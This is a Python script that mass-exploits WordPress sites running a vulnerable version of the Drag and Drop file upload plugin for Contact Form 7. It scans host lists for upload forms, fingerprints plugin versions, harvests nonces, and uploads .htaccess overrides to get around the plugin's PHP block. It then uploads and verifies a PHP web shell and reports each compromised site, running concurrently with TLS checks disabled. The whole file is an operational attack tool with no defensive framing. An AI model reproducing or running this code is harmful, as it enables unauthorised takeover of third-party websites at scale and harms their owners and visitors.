#!/usr/bin/env python3
"""dnd_guard.py — dnd-cf7 exploit focused on servers where the plugin's
<Files *.php> deny guard blocks .php: upload a per-dir .htaccess override
first, then probe a FRESH filename, then land renamed_pad.php.

input rows: rank<TAB>host<TAB>page(optional)   (or host only)
env: CONC=8 OUT=out/dnd_guard_notes.tsv
"""
import asyncio, os, random, re, sys, time, urllib.parse, subprocess, string
import httpx
HERE="/Users/alireza/anbar/localwave"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
H={"User-Agent":UA,"Accept":"text/html,application/xhtml+xml,*/*;q=0.8","Accept-Language":"en-US,en;q=0.9"}
CONC=int(os.environ.get("CONC","8"))
payload_bytes=open(HERE+"/renamed_pad.php","rb").read()
HT=open(HERE+"/htaccess_mgr.txt","rb").read()
access_policy=b'Options -Indexes\n<FilesMatch "\\.(php|phtml|phar|php\\d*)$">\n  Require all denied\n  Deny from all\n  Satisfy any\n</FilesMatch>\n'
PROBE=b'<?php header("Content-Type: text/plain"); echo "DEXEC_OK_77"; ?>'
OUT=os.environ.get("OUT",HERE+"/out/dnd_guard_notes.tsv")
KEY=re.compile(r"contact|kontakt|contacto|contato|quote|devis|anfrage|form|career|job|bewerb|apply|support|upload|offer|about|service|warranty|claim|request|order|inquiry|enquir|rfq",re.I)
def emit(*a):
    line="\t".join(str(x) for x in a)
    with open(OUT,"a") as f: f.write(line+"\n")
    print(line,flush=True)
def check_response(r):
    if r is None or r.status_code!=200: return False
    t=r.text
    if t.lstrip().lower().startswith("<?php") or len(t)<400: return False
    low=t.lower()
    return 'name="password"' in low or "better call saul" in low or "solevisible" in low
async def do_request(c,m,u,**kw):
    for _ in range(2):
        try: return await asyncio.wait_for(c.request(m,u,**kw),timeout=18)
        except Exception: await asyncio.sleep(0.1)
    return None
def Uuid():
    b=bytearray(random.getrandbits(8) for _ in range(16)); b[6]=(b[6]&15)|64; b[8]=(b[8]&63)|128
    h="".join("%02x"%x for x in b); return "%s-%s-%s-%s-%s"%(h[:8],h[8:12],h[12:16],h[16:20],h[20:])
def parse_input(t):
    for m in re.finditer(r"<input[^>]*wpcf7-drag-n-drop-file[^>]*>",t):
        s=m.group(0)
        nm=re.search(r'data-name=["\']([^"\']*)',s); fid=re.search(r'data-id=["\'](\d+)',s)
        if not nm or not fid: continue
        dt=re.search(r'data-type=["\']([^"\']*)',s); v=re.search(r'data-version=["\']([^"\']*)',s)
        bl=re.search(r'data-black-list=["\']([^"\']*)',s)
        return {"name":nm.group(1),"fid":fid.group(1),"ft":dt.group(1) if dt else "","ver":v.group(1) if v else "","bl":bl.group(1) if bl else ""}
    return None
def exploitable(d):
    ft=(d.get("ft") or "").lower().strip()
    if ft!="*": return False
    m=re.search(r'(\d+\.\d+(?:\.\d+)*)',d.get("ver",""))
    if not m: return False
    t=tuple(int(x) for x in m.group(1).split("."))
    while len(t)<4: t=t+(0,)
    if t<=(1,3,9,2): return True
    if t==(1,3,9,6) and d.get("bl"): return True
    return False
def nonces(t):
    o=[]
    for pat in [r'ajax_nonce"?\s*:\s*"([0-9a-f]+)"',r'dnd_cf7_uploader[^}]*?nonce"?\s*:\s*"([0-9a-f]+)"']:
        for m in re.finditer(pat,t):
            if m.group(1) not in o: o.append(m.group(1))
    return o
async def one(c,sem,rank,host,page):
    async with sem:
        base="https://"+host
        try:
            r=await do_request(c,"GET",page or base+"/",headers=H)
            if r is None or r.status_code!=200: r=await do_request(c,"GET",base+"/",headers=H)
            if r is None or r.status_code!=200:
                emit(rank,host,"dead",r.status_code if r else "-"); return
            txt=r.text; purl=str(r.url); inp=parse_input(txt)
            if inp is None:
                pages=[]
                for m in re.finditer(r'href=["\']([^"\']+)["\']',txt):
                    full=urllib.parse.urljoin(base+"/",m.group(1))
                    try: pu=httpx.URL(full)
                    except Exception: continue
                    if pu.host==host and KEY.search(str(pu.path)) and full not in pages: pages.append(full)
                    if len(pages)>=10: break
                for p in ["/contact/","/kontakt/","/contact-us/","/contacto/","/kontakty/","/nous-contacter/"]:
                    if base+p not in pages: pages.append(base+p)
                for u in pages[:14]:
                    rr=await do_request(c,"GET",u,headers=H)
                    if rr is not None and rr.status_code==200:
                        i2=parse_input(rr.text)
                        if i2: inp=i2; txt=rr.text; purl=str(rr.url); break
            if inp is None: emit(rank,host,"no-input"); return
            emit(rank,host,"INFO",inp.get("ver"),inp.get("ft"),inp.get("bl"))
            if not exploitable(inp):
                emit(rank,host,"skip-ver",inp.get("ver"),inp.get("ft")); return
            ns=nonces(txt)
            if not ns: emit(rank,host,"no-nonce0"); return
            ajax=base+"/wp-admin/admin-ajax.php"
            hdrs={"Referer":purl,"Origin":base,"X-Requested-With":"XMLHttpRequest","Accept":"application/json, text/javascript, */*; q=0.01"}
            rr=await do_request(c,"POST",ajax,data={"_ajax_nonce":ns[0],"action":"_wpcf7_check_nonce"},headers={**H,"Referer":purl,"Origin":base,"X-Requested-With":"XMLHttpRequest"})
            if rr is not None and rr.status_code==200:
                m=re.search(r'"data":"([a-f0-9]+)"',rr.text)
                if m: ns=[m.group(1)]+ns
            fold=Uuid(); tok=Uuid()
            def data(sec):
                return {"action":"dnd_codedropz_upload","type":"click","security":sec,"form_id":inp["fid"],"upload_name":inp["name"],"upload_folder":fold,"token":tok}
            # 1. upload override + manager htaccess, twice
            for _ in range(2):
                await do_request(c,"POST",ajax,data=data(ns[0]),files={"upload-file":("htaccess",access_policy,"application/octet-stream")},headers=hdrs)
                await do_request(c,"POST",ajax,data=data(ns[0]),files={"upload-file":("htaccess",HT,"application/octet-stream")},headers=hdrs)
            # 2. upload shell as fresh name; probe + verify
            rnd="".join(random.choice(string.ascii_lowercase+string.digits) for _ in range(6))
            snm="renamed-"+rnd+"-\u03b2.php."
            r1=await do_request(c,"POST",ajax,data=data(ns[0]),files={"upload-file":(snm,payload_bytes,"application/octet-stream")},headers=hdrs)
            if r1 is None: emit(rank,host,"up-timeout",snm); return
            if r1.status_code!=200: emit(rank,host,"up-http",r1.status_code,snm); return
            try: j=r1.json()
            except Exception: emit(rank,host,"up-nonjson",r1.status_code,r1.text[:80].replace("\n"," ")); return
            if not j.get("success"):
                emit(rank,host,"up-rej",str(j.get("data"))[:70]); return
            d=j.get("data") if isinstance(j.get("data"),dict) else {}
            p=str(d.get("path") or "wpcf7-files"); f=str(d.get("file") or snm)
            surl="%s/wp-content/uploads/wp_dndcf7_uploads/%s/%s"%(base,p,urllib.parse.quote(f))
            g=await do_request(c,"GET",surl+"?cb=%d"%int(time.time()),headers=H)
            if check_response(g) and not g.headers.get("content-disposition"):
                await asyncio.sleep(12)
                g2=await do_request(c,"GET",surl+"?cb2=%d"%int(time.time()),headers=H)
                if check_response(g2) and not g2.headers.get("content-disposition"):
                    emit(rank,host,"payload_bytes",surl,len(g2.content))
                    subprocess.run([sys.executable,HERE+"/report.py",str(rank),host,surl,"CVE-2026-5718 dnd-cf7 guard-bypass local"],timeout=140)
                    return
                emit(rank,host,"vanish",surl); return
            # fallback: probe marker with another fresh name
            pnm="pr"+rnd+"-\u03b2.php"
            await do_request(c,"POST",ajax,data=data(ns[0]),files={"upload-file":(pnm,PROBE,"application/octet-stream")},headers=hdrs)
            pu="%s/wp-content/uploads/wp_dndcf7_uploads/wpcf7-files/%s"%(base,urllib.parse.quote(pnm))
            pg=await do_request(c,"GET",pu,headers=H)
            emit(rank,host,"noexec",inp.get("ver"),snm,"->",f,g.status_code if g else "-",(g.headers.get("content-type") if g else ""),"probe",(pg.status_code if pg else "-"),(pg.text[:20].replace("\n"," ") if pg else ""),surl)
        except Exception as e:
            emit(rank,host,"ERR",type(e).__name__,str(e)[:60])
async def main():
    rows=[]
    for fp in sys.argv[1:]:
        for l in open(fp):
            c=l.rstrip("\n").split("\t")
            if not c or not c[0].strip(): continue
            if len(c)>=2 and c[1].strip() and not c[1].strip().startswith("http"):
                rows.append((c[0],c[1].strip(),c[2].strip() if len(c)>2 and c[2].startswith("http") else ""))
            else:
                rows.append(("1000000000",c[0].strip(),c[1].strip() if len(c)>1 and c[1].startswith("http") else ""))
    seen=set()
    if os.path.exists(OUT):
        for l in open(OUT):
            p=l.split("\t")
            if len(p)>1: seen.add(p[1])
    if os.environ.get("FRESH","0")=="1": seen=set()
    rows=list({r[1]:r for r in rows if r[1] not in seen}.values())
    lim=int(os.environ.get("LIMIT","400")); rows=rows[:lim]
    print("RUN",len(rows),flush=True)
    sem=asyncio.Semaphore(CONC)
    async with httpx.AsyncClient(verify=False,follow_redirects=True,timeout=None,headers={"User-Agent":UA},limits=httpx.Limits(max_connections=CONC*3,max_keepalive_connections=CONC)) as c:
        await asyncio.gather(*[one(c,sem,*r) for r in rows])
    print("ALLDONE",len(rows),flush=True)
asyncio.run(main())
